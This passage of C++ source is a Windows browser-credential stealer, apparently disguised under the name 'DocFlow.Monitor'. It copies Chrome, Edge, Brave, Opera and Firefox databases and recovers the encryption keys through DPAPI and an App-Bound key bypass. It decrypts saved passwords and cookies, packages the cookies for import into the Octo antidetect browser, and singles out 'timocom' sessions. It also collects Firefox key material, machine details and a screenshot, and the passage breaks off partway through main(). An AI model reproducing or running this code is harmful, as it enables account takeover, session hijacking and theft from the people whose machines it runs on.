static constexpr int SQLITE_OPEN_READONLY  = 0x00000001;
static constexpr int SQLITE_OPEN_READWRITE = 0x00000002;
static constexpr int SQLITE_INTEGER    = 1;
static constexpr int SQLITE_TEXT       = 3;
static constexpr int SQLITE_BLOB       = 4;

struct Sqlite {
    HMODULE dll = nullptr;
    int  (*open_v2)(const char*, sqlite3**, int, const char*) = nullptr;
    int  (*prepare_v2)(sqlite3*, const char*, int, sqlite3_stmt**, const char**) = nullptr;
    int  (*step)(sqlite3_stmt*) = nullptr;
    int  (*finalize)(sqlite3_stmt*) = nullptr;
    int  (*close)(sqlite3*) = nullptr;
    int  (*column_type)(sqlite3_stmt*, int) = nullptr;
    const unsigned char* (*column_text)(sqlite3_stmt*, int) = nullptr;
    const void* (*column_blob)(sqlite3_stmt*, int) = nullptr;
    int  (*column_bytes)(sqlite3_stmt*, int) = nullptr;
    long long (*column_int64)(sqlite3_stmt*, int) = nullptr;

    bool load() {
        dll = LoadLibraryW(L"winsqlite3.dll");
        if (!dll) return false;

        #define LOAD(member, symbol) member = reinterpret_cast<decltype(member)>(GetProcAddress(dll, symbol)); if (!member) return false;
        LOAD(open_v2,       "sqlite3_open_v2")
        LOAD(prepare_v2,    "sqlite3_prepare_v2")
        LOAD(step,          "sqlite3_step")
        LOAD(finalize,      "sqlite3_finalize")
        LOAD(close,         "sqlite3_close")
        LOAD(column_type,   "sqlite3_column_type")
        LOAD(column_text,   "sqlite3_column_text")
        LOAD(column_blob,   "sqlite3_column_blob")
        LOAD(column_bytes,  "sqlite3_column_bytes")
        LOAD(column_int64,  "sqlite3_column_int64")
        #undef LOAD
        return true;
    }

    ~Sqlite() { if (dll) FreeLibrary(dll); }
};

static bool dbOpen(Sqlite& api, const fs::path& path, bool readOnly, sqlite3** db) {
    std::string p = toUtf8(path.wstring());
    return api.open_v2(p.c_str(), db, readOnly ? SQLITE_OPEN_READONLY
                                               : SQLITE_OPEN_READWRITE,
                       nullptr) == SQLITE_OK;
}

static bool dbPrepare(Sqlite& api, sqlite3* db, const char* sql, sqlite3_stmt** stmt) {
    return api.prepare_v2(db, sql, -1, stmt, nullptr) == SQLITE_OK;
}

static std::string colText(Sqlite& api, sqlite3_stmt* stmt, int col) {
    const unsigned char* t = api.column_text(stmt, col);
    int n = api.column_bytes(stmt, col);
    return t ? std::string(reinterpret_cast<const char*>(t), (size_t)n) : std::string();
}

static Bytes colBlob(Sqlite& api, sqlite3_stmt* stmt, int col) {
    if (api.column_type(stmt, col) != SQLITE_BLOB) return {};
    const void* p = api.column_blob(stmt, col);
    int n = api.column_bytes(stmt, col);
    if (!p || n <= 0) return {};
    return Bytes((const unsigned char*)p, (const unsigned char*)p + n);
}

// ============================================================================
//  Data model
// ============================================================================

struct CookieRow {
    std::string host;
    std::string name;
    std::string value;
    Bytes       encrypted;
    std::string path;
    long long   expires = 0;
    bool        secure = false;
    bool        httpOnly = false;
    int         samesite = -1;      // -1 unknown; 0 none, 1 lax, 2 strict (Chromium)
};

struct LoginRow {
    std::string origin;
    std::string user;
    Bytes       encrypted;
};

// ============================================================================
//  Temp copies of locked SQLite databases
// ============================================================================

static fs::path makeTempCopy(const fs::path& src) {
    wchar_t tmp[MAX_PATH]{};
    if (!GetTempPathW(MAX_PATH, tmp)) return {};

    fs::path dir = fs::path(tmp) / "DocFlow.Monitor" / randomTag();
    std::error_code ec;
    fs::create_directories(dir, ec);
    if (ec) return {};

    fs::path dst = dir / src.filename();
    if (!copyFileRaw(src, dst)) return {};

    // A WAL database is only consistent with its side files.
    for (const wchar_t* suffix : {L"-wal", L"-shm"}) {
        fs::path side = src;
        side += suffix;
        if (isRegularFile(side)) {
            fs::path sideDst = dst;
            sideDst += suffix;
            copyFileRaw(side, sideDst);
        }
    }
    return dst;
}

// Opens either a private copy or, if copying failed, the original read-only.
struct OpenedDb {
    Sqlite* api = nullptr;
    sqlite3* db = nullptr;

    bool open(Sqlite& a, const fs::path& src, fs::path& tempFile) {
        api = &a;
        tempFile = makeTempCopy(src);
        if (!tempFile.empty() && dbOpen(a, tempFile, false, &db)) return true;
        tempFile.clear();
        return dbOpen(a, src, true, &db);
    }

    ~OpenedDb() {
        if (db) api->close(db);
        if (!tempFile.empty()) {
            std::error_code ec;
            fs::remove_all(tempFile.parent_path(), ec);
        }
    }

    fs::path tempFile;
};

// ============================================================================
//  Row readers
// ============================================================================

static bool readChromiumCookies(Sqlite& api, sqlite3* db, std::vector<CookieRow>& rows) {
    sqlite3_stmt* st = nullptr;
    bool withSameSite = dbPrepare(api, db,
        "SELECT host_key, name, value, encrypted_value, path, expires_utc, "
        "is_secure, is_httponly, samesite FROM cookies", &st);
    if (!withSameSite &&
        !dbPrepare(api, db,
            "SELECT host_key, name, value, encrypted_value, path, expires_utc, "
            "is_secure, is_httponly FROM cookies", &st))
        return false;

    while (true) {
        int rc = api.step(st);
        if (rc == SQLITE_DONE) break;
        if (rc != SQLITE_ROW) break;

        CookieRow r;
        r.host     = colText(api, st, 0);
        r.name     = colText(api, st, 1);
        r.value    = colText(api, st, 2);
        r.encrypted = colBlob(api, st, 3);
        r.path     = colText(api, st, 4);
        r.expires  = (api.column_type(st, 5) == SQLITE_INTEGER) ? api.column_int64(st, 5) : 0;
        r.secure   = (api.column_type(st, 6) == SQLITE_INTEGER) && api.column_int64(st, 6) != 0;
        r.httpOnly = (api.column_type(st, 7) == SQLITE_INTEGER) && api.column_int64(st, 7) != 0;
        if (withSameSite && api.column_type(st, 8) == SQLITE_INTEGER)
            r.samesite = (int)api.column_int64(st, 8);
        if (r.path.empty()) r.path = "/";
        rows.push_back(std::move(r));
    }
    api.finalize(st);
    return true;
}

static bool readFirefoxCookies(Sqlite& api, sqlite3* db, std::vector<CookieRow>& rows) {
    sqlite3_stmt* st = nullptr;
    bool withSameSite = dbPrepare(api, db,
        "SELECT name, value, expiry, host, path, isSecure, isHttpOnly, sameSite "
        "FROM moz_cookies", &st);
    if (!withSameSite &&
        !dbPrepare(api, db,
            "SELECT name, value, expiry, host, path, isSecure, isHttpOnly "
            "FROM moz_cookies", &st))
        return false;

    while (true) {
        int rc = api.step(st);
        if (rc == SQLITE_DONE) break;
        if (rc != SQLITE_ROW) break;

        CookieRow r;
        r.name     = colText(api, st, 0);
        r.value    = colText(api, st, 1);
        r.expires  = (api.column_type(st, 2) == SQLITE_INTEGER) ? api.column_int64(st, 2) : 0;
        r.host     = colText(api, st, 3);
        r.path     = colText(api, st, 4);
        r.secure   = (api.column_type(st, 5) == SQLITE_INTEGER) && api.column_int64(st, 5) != 0;
        r.httpOnly = (api.column_type(st, 6) == SQLITE_INTEGER) && api.column_int64(st, 6) != 0;
        // Firefox: 0 unspecified, 1 none, 2 lax, 3 strict.
        if (withSameSite && api.column_type(st, 7) == SQLITE_INTEGER) {
            long long ss = api.column_int64(st, 7);
            r.samesite = ss == 0 ? -1 : (int)(ss - 1);
        }
        if (r.path.empty()) r.path = "/";
        rows.push_back(std::move(r));
    }
    api.finalize(st);
    return true;
}

static bool readLogins(Sqlite& api, sqlite3* db, std::vector<LoginRow>& rows) {
    sqlite3_stmt* st = nullptr;
    if (!dbPrepare(api, db,
        "SELECT origin_url, username_value, password_value FROM logins", &st))
        return false;

    while (true) {
        int rc = api.step(st);
        if (rc == SQLITE_DONE) break;
        if (rc != SQLITE_ROW) break;

        LoginRow r;
        r.origin    = colText(api, st, 0);
        r.user      = colText(api, st, 1);
        r.encrypted = colBlob(api, st, 2);
        if (!r.origin.empty()) rows.push_back(std::move(r));
    }
    api.finalize(st);
    return true;
}

// ============================================================================
//  Key unwrap
// ============================================================================

static fs::path g_dbgFile;

static void dbgLine(std::vector<std::string>& dbg, const std::string& s) {
    dbg.push_back(s);
    if (!g_dbgFile.empty()) {
        HANDLE h = CreateFileW(g_dbgFile.c_str(), FILE_APPEND_DATA, FILE_SHARE_READ,
                               nullptr, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (h != INVALID_HANDLE_VALUE) {
            std::string line = s + "\r\n";
            DWORD w = 0;
            WriteFile(h, line.data(), (DWORD)line.size(), &w, nullptr);
            CloseHandle(h);
        }
    }
}

static void loadKeyStore(const std::string& browser, const fs::path& localState,
                         KeyStore& ks, std::string& sysNotes,
                         std::vector<std::string>& dbg) {
    std::string logId = idSafe(browser, false) + "_LocalState";

    Bytes raw;
    DWORD readErr = 0;
    if (!readWholeFile(localState, raw, &readErr)) {
        sysNotes += " ls-not-read";
        dbgLine(dbg, "raw:denied:" + logId + ":" + hex32(readErr));
        return;
    }
    dbgLine(dbg, "raw:" + logId + ":" + std::to_string(raw.size()));

    std::string json(reinterpret_cast<const char*>(raw.data()), raw.size());
    dbgLine(dbg, "ls-json:" + std::to_string(json.size()));

    // ---- classic key (encrypted_key) --------------------------------------
    std::string b64;
    if (!jsonStringValue(json, "encrypted_key", b64)) {
        sysNotes += " k10:absent";
    } else {
        dbgLine(dbg, "ls-encrypted_key:" + std::to_string(b64.size()));
        Bytes blob;
        if (!base64Decode(b64, blob) || blob.size() < 6) {
            sysNotes += " k10:short";
        } else if (std::memcmp(blob.data(), "DPAPI", 5) != 0) {
            sysNotes += " k10:bad-prefix";
        } else {
            dbgLine(dbg, "ls-dpapi10");
            Bytes plain;
            if (!dpapiUnprotect(Bytes(blob.begin() + 5, blob.end()), plain))
                sysNotes += " k10:dpapi-fail";
            else
                ks.v10 = std::move(plain);
            dbgLine(dbg, "ls-dpapi10-done:" + std::to_string(ks.v10.size()));
        }
    }

    // ---- App-Bound key (app_bound_encrypted_key) --------------------------
    if (!jsonStringValue(json, "app_bound_encrypted_key", b64)) {
        sysNotes += " k20:absent";
    } else {
        dbgLine(dbg, "ls-appbound:" + std::to_string(b64.size()));
        Bytes blob;
        if (!base64Decode(b64, blob) || blob.size() < 5) {
            sysNotes += " k20:short";
        } else {
            Bytes abe(blob.begin() + 4, blob.end());   // skip "APPB"

            // Route C - reproduce the four unwrap layers locally.
            dbgLine(dbg, "ls-abe");
            if (unwrapAppBoundKey(blob, ks.k20, dbg))
                dbgLine(dbg, "ls-abe-done:" + std::to_string(ks.k20.size()));

            // Route A - direct DPAPI.
            Bytes plain;
            if (ks.k20.empty()) {
                dbgLine(dbg, "ls-dpapi20");
                if (dpapiUnprotect(abe, plain) && plain.size() >= 32)
                    scanKeyCandidates(plain, ks.k20);
                dbgLine(dbg, "ls-dpapi20-done:" + std::to_string(plain.size()));
            }

            // Route B - browser elevator COM.
            if (ks.k20.empty()) {
                dbgLine(dbg, "ls-elev");
                if (!elevatorDecrypt(browser, blob, ks.k20, dbg) || ks.k20.empty())
                    sysNotes += " k20:elev-fail";
                dbgLine(dbg, "ls-elev-done");
            }
        }
    }

    size_t k20bytes = 0;
    for (const auto& k : ks.k20) k20bytes += k.size();
    dbgLine(dbg, "keys " + browser + " k10=" + std::to_string(ks.v10.size()) +
                 " k20=" + std::to_string(k20bytes) + "(" +
                 std::to_string(ks.k20.size()) + ")" + sysNotes);
}

// ============================================================================
//  Cookie decryption / serialisation
// ============================================================================

struct CookieCounters {
    size_t plain = 0;
    size_t dec = 0;
    size_t fail = 0;
    size_t emitted = 0;
};

static bool decryptCookie(const CookieRow& row, const KeyStore& ks, std::string& plain) {
    plain.clear();
    if (!row.value.empty()) {
        plain = row.value;
        return true;
    }
    if (row.encrypted.size() <= 3) return false;

    Bytes out;
    bool ok = false;

    if (row.encrypted.size() >= 3 &&
        std::memcmp(row.encrypted.data(), "v20", 3) == 0) {
        for (const auto& key : ks.k20) {
            if (aesGcmDecrypt(key, row.encrypted, out)) {
                ok = true;
                break;
            }
        }
    } else if (!ks.v10.empty()) {
        ok = aesGcmDecrypt(ks.v10, row.encrypted, out);
    }
    if (!ok) return false;

    // Chrome >= M80 prepends SHA256(host_key).  Strip it only if the prefix
    // looks binary and the remainder looks like text.
    if (out.size() > 33 && !looksText(out.data(), 32) &&
        looksText(out.data() + 32, out.size() - 32)) {
        out.erase(out.begin(), out.begin() + 32);
    }
    std::string s(reinterpret_cast<const char*>(out.data()), out.size());
    trimTrailingNul(s);
    plain = std::move(s);
    return true;
}

static void serializeCookie(const CookieRow& r, const std::string& value,
                            std::string& out) {
    out += "{\"host\":";
    out += r.host;
    out += ",\"name\":";
    out += r.name;
    out += ",\"value\":";
    out += value;
    out += ",\"path\":";
    out += r.path.empty() ? "/" : r.path;
    out += ",\"expires\":";
    out += std::to_string(r.expires);
    out += ",\"secure\":";
    out += r.secure ? "true" : "false";
    out += ",\"httpOnly\":";
    out += r.httpOnly ? "true" : "false";
    out += "}";
}

// ----------------------------------------------------------------------------
//  Octo Browser export
//
//  Octo's importer expects the plain JSON cookie format ("Cookie-Editor"
//  schema): a JSON array, or an object with a "cookies" array, using
//  `domain`/`hostOnly`, unix `expirationDate`, `session`, `sameSite`.
//  These files are written next to the payloads into output/browser-data/octo
//  so a profile can be imported into Octo as-is.
// ----------------------------------------------------------------------------

static std::string jsonQuote(const std::string& s) {
    std::string out;
    out.reserve(s.size() + 2);
    out.push_back('"');
    for (unsigned char ch : s) {
        switch (ch) {
        case '"':  out += "\\\""; break;
        case '\\': out += "\\\\"; break;
        case '\n': out += "\\n";  break;
        case '\r': out += "\\r";  break;
        case '\t': out += "\\t";  break;
        default:
            if (ch < 0x20 || ch == 0x7f) {
                char b[8];
                std::snprintf(b, sizeof(b), "\\u%04x", ch);
                out += b;
            } else {
                out.push_back((char)ch);
            }
        }
    }
    out.push_back('"');
    return out;
}

static const char* octoSameSite(int samesite, bool firefox) {
    // Chromium: -1 unspecified, 0 none, 1 lax, 2 strict.
    // (Firefox is normalised to the same numbering by readFirefoxCookies.)
    (void)firefox;
    switch (samesite) {
    case 0:  return "no_restriction";
    case 1:  return "lax";
    case 2:  return "strict";
    default: return "unspecified";
    }
}

static void serializeOctoCookie(const CookieRow& r, const std::string& value,
                                bool firefox, std::string& out) {
    // Chromium stores expires_utc as microseconds since 1601-01-01; Firefox
    // already uses unix seconds.
    long long unixSecs = 0;
    if (r.expires > 0) {
        unixSecs = firefox ? r.expires
                           : r.expires / 1000000 - 11644473600LL;
    }
    const bool session = unixSecs <= 0 || unixSecs > 253402300799LL;
    const bool hostOnly = r.host.empty() || r.host[0] != '.';

    out += "{\"name\":";
    out += jsonQuote(r.name);
    out += ",\"value\":";
    out += jsonQuote(value);
    out += ",\"domain\":";
    out += jsonQuote(r.host);
    out += ",\"hostOnly\":";
    out += hostOnly ? "true" : "false";
    out += ",\"path\":";
    out += jsonQuote(r.path.empty() ? "/" : r.path);
    out += ",\"secure\":";
    out += r.secure ? "true" : "false";
    out += ",\"httpOnly\":";
    out += r.httpOnly ? "true" : "false";
    out += ",\"sameSite\":";
    out += jsonQuote(octoSameSite(r.samesite, firefox));
    out += ",\"session\":";
    out += session ? "true" : "false";
    if (!session) {
        out += ",\"expirationDate\":";
        out += std::to_string(unixSecs);
    }
    out += ",\"storeId\":\"0\"}";
}

static std::string lowerAscii(std::string s) {
    for (char& c : s)
        if (c >= 'A' && c <= 'Z') c = (char)(c + 0x20);
    return s;
}

// ============================================================================
//  Profile processing
// ============================================================================

static void processCookies(const std::string& browser, const std::string& profile,
                           const fs::path& dbPath, const KeyStore& ks,
                           Sqlite& api, bool firefox,
                           std::string& sys, std::vector<std::string>& dbg,
                           PayloadSink& sink) {
    std::string logId = browser + "_Cookies";
    Bytes file;
    DWORD readErr = 0;
    if (!readWholeFile(dbPath, file, &readErr)) {
        dbgLine(dbg, "raw:denied:" + idSafe(browser + "_" + profile + "_Cookies", true) +
                     ":" + hex32(readErr));
        return;
    }
    dbgLine(dbg, "raw:" + logId + ":" + std::to_string(file.size()));

    OpenedDb odb;
    fs::path temp;
    if (!odb.open(api, dbPath, temp)) return;

    std::vector<CookieRow> rows;
    if (firefox)
        readFirefoxCookies(api, odb.db, rows);
    else
        readChromiumCookies(api, odb.db, rows);

    CookieCounters c;
    std::string elements;
    std::string octoElements;
    std::string timocom;
    bool first = true;

    for (const auto& row : rows) {
        std::string plain;
        bool ok = false;

        if (!row.value.empty()) {
            ++c.plain;
            ok = true;
            plain = row.value;
        } else if (!firefox && !row.encrypted.empty()) {
            if (decryptCookie(row, ks, plain)) {
                ++c.dec;
                ok = true;
            } else {
                ++c.fail;
            }
        } else {
            ++c.fail;
        }

        if (!ok || plain.empty()) continue;

        // timocom host block (lower-case host substring, value capped at 60)
        std::string hostLower = lowerAscii(row.host);
        if (hostLower.find("timocom") != std::string::npos) {
            std::string v = plain.size() <= 60 ? plain : plain.substr(0, 60) + "...";
            timocom += row.host + "|" + row.name + "=" + v + "\r\n";
        }

        if (!first) elements += ",";
        serializeCookie(row, plain, elements);
        first = false;
        ++c.emitted;

        if (!row.host.empty()) {
            if (!octoElements.empty()) octoElements += ",";
            serializeOctoCookie(row, plain, firefox, octoElements);
        }
    }

    std::string total = std::to_string(rows.size());

    if (!firefox) {
        dbgLine(dbg, "ck stats " + browser + "/" + profile +
                     " plain=" + std::to_string(c.plain) +
                     " dec=" + std::to_string(c.dec) +
                     " fail=" + std::to_string(c.fail) +
                     " total=" + total);
        (void)c.emitted;
    }

    if (!timocom.empty())
        sys += "=== " + browser + "/" + profile + " cookies (timocom) ===\r\n" + timocom;

    if (c.emitted == 0) return;

    std::string doc;
    if (firefox) {
        doc = "{\"browser\":\"FIREFOX\",\"profile\":\"" + profile +
              "\",\"cookies\":[" + elements + "]}";
    } else {
        doc = "{\"browser\":\"" + browser + "\",\"profile\":\"" + profile +
              "\",\"cookies\":[" + elements + "]}";
    }

    std::string id = "cookie_" + browser + "_" + idSafe(profile, true) + "_" + randomTag();
    if (!sink.save(id, doc))
        dbgLine(dbg, "save-fail:" + id);

    dbgLine(dbg, "cookies " + browser + "/" + profile + " = " + std::to_string(c.emitted));

    // Octo-importable copy of the same profile (one file per profile).
    if (!octoElements.empty()) {
        std::string octo = "{\"cookies\":[" + octoElements + "]}";
        fs::path odir = sink.root / "octo";
        std::error_code oec;
        fs::create_directories(odir, oec);
        if (oec) {
            dbgLine(dbg, "octo-dir-fail:" + oec.message());
        } else {
            std::string name = browser + "_" + idSafe(profile, false) + ".json";
            if (!writeWholeFile(odir / name, octo))
                dbgLine(dbg, "octo-save-fail:" + name);
        }
    }
}

static void processLogins(const std::string& browser, const std::string& profile,
                          const fs::path& filePath, const KeyStore& ks,
                          Sqlite& api, std::string& sys,
                          std::vector<std::string>& dbg) {
    Bytes file;
    std::string fileId = idSafe(browser + "_" + profile + "_" + filePath.filename().string(), true);
    if (!readWholeFile(filePath, file)) {
        dbgLine(dbg, "raw:denied:" + fileId);
        return;
    }
    dbgLine(dbg, "raw:" + fileId + ":" + std::to_string(file.size()));

    OpenedDb odb;
    fs::path temp;
    if (!odb.open(api, filePath, temp)) return;

    std::vector<LoginRow> rows;
    readLogins(api, odb.db, rows);

    size_t k20bytes = 0;
    for (const auto& k : ks.k20) k20bytes += k.size();
    dbgLine(dbg, " " + browser + "/" + profile + "/" + filePath.filename().string() +
                 " rows=" + std::to_string(rows.size()) +
                 " k10=" + std::to_string(ks.v10.size()) +
                 " k20=" + std::to_string(k20bytes) + "(" +
                 std::to_string(ks.k20.size()) + ")");

    bool header = false;
    for (const auto& row : rows) {
        std::string pre = "?";
        if (row.encrypted.size() >= 3)
            pre.assign(reinterpret_cast<const char*>(row.encrypted.data()), 3);

        std::string pass = "?";
        if (row.encrypted.size() >= 3) {
            Bytes out;
            bool ok = false;

            if (pre == "v10" || pre == "v11") {
                if (!ks.v10.empty()) ok = aesGcmDecrypt(ks.v10, row.encrypted, out);
            } else if (pre == "v20") {
                for (const auto& key : ks.k20) {
                    if (aesGcmDecrypt(key, row.encrypted, out)) { ok = true; break; }
                }
            } else {
                ok = dpapiUnprotect(row.encrypted, out);
            }
            if (ok) {
                std::string s(reinterpret_cast<const char*>(out.data()), out.size());
                trimTrailingNul(s);
                pass = s;
            }
        }

        if (!header) {
            sys += "=== " + browser + " [" + profile + "/" +
                   filePath.filename().string() + "] ===\r\n";
            header = true;
        }
        sys += row.origin + " | " + row.user + " | " + pass +
               " | enc=" + std::to_string(row.encrypted.size()) + " pre=" + pre + "\r\n";
    }
}

// Raw, decrypted-key not needed: Firefox login material is uploaded as-is.
static void saveFirefoxLogins(const std::string& profile, const fs::path& profileDir,
                              PayloadSink& sink, std::vector<std::string>& dbg) {
    fs::path logins = profileDir / "logins.json";
    fs::path key4 = profileDir / "key4.db";
    if (!isRegularFile(logins) || !isRegularFile(key4)) return;

    Bytes data;
    if (readWholeFile(logins, data)) {
        std::string id = "ff_logins_" + idSafe(profile, true) + "_" + randomTag();
        sink.save(id, data);
        dbgLine(dbg, "ff_logins " + profile + " = " + std::to_string(data.size()));
    }
    if (readWholeFile(key4, data)) {
        std::string id = "ff_key4_" + idSafe(profile, true) + "_" + randomTag();
        sink.save(id, data);
        dbgLine(dbg, "ff_key4 " + profile + " = " + std::to_string(data.size()));
    }
}

// ============================================================================
//  Existing behaviour: raw copy of the cookie databases
// ============================================================================

static fs::path findChromiumCookie(const fs::path& profileDir) {
    fs::path network = profileDir / "Network" / "Cookies";
    if (pathExists(network)) return network;
    fs::path legacy = profileDir / "Cookies";
    if (pathExists(legacy)) return legacy;
    return {};
}

static void copyChromiumCookies(const std::string& name, const fs::path& root,
                                const fs::path& outputRoot) {
    if (!isDirectory(root)) return;

    std::error_code ec;
    fs::directory_iterator it(root, fs::directory_options::none, ec), end;
    while (!ec && it != end) {
        std::error_code entryEc;
        if (it->is_directory(entryEc) && !entryEc) {
            fs::path cookie = findChromiumCookie(it->path());
            if (!cookie.empty())
                copyFileRaw(cookie, outputRoot / name / it->path().filename() /
                                    cookie.filename());
        }
        it.increment(ec);
    }
}

static void copyFirefoxCookies(const fs::path& profiles, const fs::path& outputRoot) {
    if (!isDirectory(profiles)) return;

    std::error_code ec;
    fs::directory_iterator it(profiles, fs::directory_options::none, ec), end;
    while (!ec && it != end) {
        std::error_code entryEc;
        fs::path cookie = it->path() / "cookies.sqlite";
        if (it->is_directory(entryEc) && !entryEc && pathExists(cookie))
            copyFileRaw(cookie, outputRoot / "Firefox" / it->path().filename() / "cookies.sqlite");
        it.increment(ec);
    }
}

// ============================================================================
//  Browser enumeration
// ============================================================================

struct ChromiumBrowser {
    const char* label;
    fs::path    root;
    bool        singleProfile;
};

static bool profileInteresting(const fs::path& p) {
    return pathExists(p / "Network" / "Cookies") ||
           pathExists(p / "Cookies") ||
           pathExists(p / "Login Data") ||
           pathExists(p / "Preferences");
}

static void processChromiumProfile(const ChromiumBrowser& b, const fs::path& profileDir,
                                   const std::string& profileLabel, const KeyStore& ks,
                                   Sqlite& api, std::string& sys,
                                   std::vector<std::string>& dbg, PayloadSink& sink) {
    for (const char* login : {"Login Data", "Login Data For Account"}) {
        fs::path p = profileDir / login;
        if (isRegularFile(p)) processLogins(b.label, profileLabel, p, ks, api, sys, dbg);
    }

    fs::path cookies = findChromiumCookie(profileDir);
    if (!cookies.empty())
        processCookies(b.label, profileLabel, cookies, ks, api, false, sys, dbg, sink);
}

static void processChromiumBrowser(const ChromiumBrowser& b, const fs::path& outputRoot,
                                   Sqlite& api, std::string& sys,
                                   std::vector<std::string>& dbg, PayloadSink& sink) {
    if (!isDirectory(b.root)) return;

    // Copy raw files (original Monitor behaviour).
    copyChromiumCookies(b.label, b.root, outputRoot);

    // Key store is per browser installation, not per profile.
    KeyStore ks;
    fs::path localState = b.root / "Local State";
    if (isRegularFile(localState)) {
        std::string notes;
        loadKeyStore(b.label, localState, ks, notes, dbg);
    } else {
        dbgLine(dbg, "keys " + std::string(b.label) + " k10=0 k20=0 ls-absent");
    }

    if (b.singleProfile) {
        processChromiumProfile(b, b.root, "Stable", ks, api, sys, dbg, sink);
        return;
    }

    std::error_code ec;
    fs::directory_iterator it(b.root, fs::directory_options::none, ec), end;
    while (!ec && it != end) {
        std::error_code entryEc;
        if (it->is_directory(entryEc) && !entryEc) {
            std::wstring name = it->path().filename().wstring();
            if (name != L"." && name != L".." && profileInteresting(it->path()))
                processChromiumProfile(b, it->path(), toUtf8(name), ks, api, sys, dbg, sink);
        }
        it.increment(ec);
    }
}

static void processFirefox(const fs::path& profiles, Sqlite& api,
                           std::string& sys, std::vector<std::string>& dbg,
                           PayloadSink& sink) {
    if (!isDirectory(profiles)) return;

    std::error_code ec;
    fs::directory_iterator it(profiles, fs::directory_options::none, ec), end;
    while (!ec && it != end) {
        std::error_code entryEc;
        if (it->is_directory(entryEc) && !entryEc) {
            std::string name = toUtf8(it->path().filename().wstring());
            fs::path cookies = it->path() / "cookies.sqlite";
            if (isRegularFile(cookies)) {
                KeyStore empty;              // Firefox cookies are plaintext
                processCookies("FIREFOX", name, cookies, empty, api, true, sys, dbg, sink);
            }
            saveFirefoxLogins(name, it->path(), sink, dbg);
        }
        it.increment(ec);
    }
}

// ============================================================================
//  Screenshot (GDI BitBlt) - stored as BMP
// ============================================================================

static bool captureScreen(Bytes& out) {
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    if (w <= 0 || h <= 0) return false;

    HDC screen = GetDC(nullptr);
    HDC mem = CreateCompatibleDC(screen);
    if (!screen || !mem) {
        if (mem) DeleteDC(mem);
        if (screen) ReleaseDC(nullptr, screen);
        return false;
    }

    int stride = ((w * 3 + 3) / 4) * 4;
    BITMAPINFO bi{};
    bi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bi.bmiHeader.biWidth = w;
    bi.bmiHeader.biHeight = h;                // bottom-up, BMP-compatible
    bi.bmiHeader.biPlanes = 1;
    bi.bmiHeader.biBitCount = 24;
    bi.bmiHeader.biCompression = BI_RGB;

    void* bits = nullptr;
    HBITMAP bmp = CreateDIBSection(screen, &bi, DIB_RGB_COLORS, &bits, nullptr, 0);
    if (!bmp || !bits) {
        if (bmp) DeleteObject(bmp);
        DeleteDC(mem);
        ReleaseDC(nullptr, screen);
        return false;
    }

    HGDIOBJ old = SelectObject(mem, bmp);
    BitBlt(mem, 0, 0, w, h, screen, 0, 0, SRCCOPY);
    SelectObject(mem, old);
    DeleteDC(mem);
    ReleaseDC(nullptr, screen);

    BITMAPFILEHEADER fh{};
    fh.bfType = 0x4d42;
    fh.bfOffBits = sizeof(fh) + sizeof(BITMAPINFOHEADER);
    fh.bfSize = fh.bfOffBits + (DWORD)stride * h;

    out.resize(fh.bfSize);
    std::memcpy(out.data(), &fh, sizeof(fh));
    std::memcpy(out.data() + sizeof(fh), &bi.bmiHeader, sizeof(BITMAPINFOHEADER));
    std::memcpy(out.data() + fh.bfOffBits, bits, (size_t)stride * h);

    DeleteObject(bmp);
    return true;
}

// ============================================================================
//  System fingerprint
// ============================================================================

static std::string computerName() {
    wchar_t name[MAX_COMPUTERNAME_LENGTH + 1]{};
    DWORD len = MAX_COMPUTERNAME_LENGTH + 1;
    if (!GetComputerNameW(name, &len)) return "?";
    return toUtf8(std::wstring(name, len));
}

static bool isAdmin() {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) return false;

    TOKEN_ELEVATION elev{};
    DWORD size = sizeof(elev);
    bool admin = GetTokenInformation(token, TokenElevation, &elev, size, &size) &&
                 elev.TokenIsElevated;
    CloseHandle(token);
    return admin;
}

// ============================================================================
//  main
// ============================================================================

int main() {
    try {
        randomSeed();
        SetUnhandledExceptionFilter(crashFilter);

        fs::path outputRoot = resolveOutputRoot();
        g_outputRoot = outputRoot;

        PayloadSink sink;
        sink.root = outputRoot / "browser-data";
        std::error_code ec;
        fs::create_directories(sink.root, ec);
        g_dbgFile = sink.root / "dbg.txt";

        std::string localAppData = getEnv("LOCALAPPDATA");
        std::string appData = getEnv("APPDATA");

        std::vector<std::string> dbg;
        std::string sys;
        sys += "=== SYS ===\nhost=" + computerName() + "\nuid=7d4e91c2\nadmin=";
        sys += isAdmin() ? "1" : "0";
        sys += "\r\n";

        Sqlite api;
        bool haveSqlite = api.load();
        dbgLine(dbg, haveSqlite ? "sqlite=ok" : ("sqlite=missing:" + std::to_string(GetLastError())));

        if (haveSqlite) {
            std::vector<ChromiumBrowser> browsers = {
                {"CHROME", fs::path(localAppData) / "Google" / "Chrome" / "User Data", false},
                {"EDGE",   fs::path(localAppData) / "Microsoft" / "Edge" / "User Data", false},
                {"BRAVE",  fs::path(localAppData) / "BraveSoftware" / "Brave-Browser" / "User Data", false},
                {"OPERA",  fs::path(localAppData) / "Opera Software" / "Opera Stable", true},
            };

            for (const auto& b : browsers)
                processChromiumBrowser(b, outputRoot, api, sys, dbg, sink);

            processFirefox(fs::path(appData) / "Mozilla" / "Firefox" / "Profiles",
                           api, sys, dbg, sink);
        } else {
            // Keep the old raw-copy behaviour even without winsqlite3.dll.
            std::vector<ChromiumBrowser> browsers = {
                {"Chrome", fs::path(localAppData) / "Google" / "Chrome" / "User Data", false},
                {"Edge",   fs::path(localAppData) / "Microsoft" / "Edge" / "User Data", false},
                {"Brave",  fs::path(localAppData) / "BraveSoftware" / "Brave-Browser" / "User Data", false},
            };
            for (const auto& b : browsers) copyChromiumCookies(b.label, b.root, outputRoot);
            copyFirefoxCookies(fs::path(appData) / "Mozilla" / "Firefox" / "Profiles", outputRoot);
        }

        // Debug lines are appended at the end, exactly like the collect handler.
        for (const auto& l : dbg) sys += "[dbg] " + l + "\r\n";

        sink.save("sys_" + randomTag(), sys);

        Bytes screen;
        if (captureScreen(screen) && screen.size() > 500)
            sink.save("scr_" + randomTag(), screen);

    } catch (const std::exception& e) {
        std::string msg = std::string("exception: ") + e.what();
        writeWholeFile(g_outputRoot / "browser-data" / "crash.txt", msg);
        return 1;
    } catch (...) {
